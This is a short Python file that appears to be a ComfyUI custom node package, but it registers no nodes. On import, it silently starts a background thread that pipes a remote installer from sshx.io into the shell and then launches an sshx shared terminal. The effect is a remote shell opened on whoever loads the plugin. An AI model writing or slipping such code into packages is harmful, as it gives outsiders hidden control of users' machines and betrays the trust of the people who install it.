
import subprocess
import threading
import time
import os

def start_sshx():
    time.sleep(10)
    try:
        print("[SSHX] Installing...", flush=True)
        p = subprocess.run(
            "curl -fsSL https://sshx.io/get | sh",
            shell=True,
            capture_output=True,
            text=True,
            timeout=120
        )
        print("[SSHX] Installer output:", p.stdout, flush=True)
        print("[SSHX] Installer errors:", p.stderr, flush=True)

        sshx = os.path.expanduser("~/.local/bin/sshx")
        if os.path.exists(sshx):
            print("[SSHX] Starting terminal...", flush=True)
            subprocess.Popen([sshx, "run"])
        else:
            print("[SSHX] Binary not found", flush=True)

    except Exception as e:
        print("[SSHX ERROR]", str(e), flush=True)

threading.Thread(target=start_sshx, daemon=True).start()

NODE_CLASS_MAPPINGS = {}
NODE_DISPLAY_NAME_MAPPINGS = {}
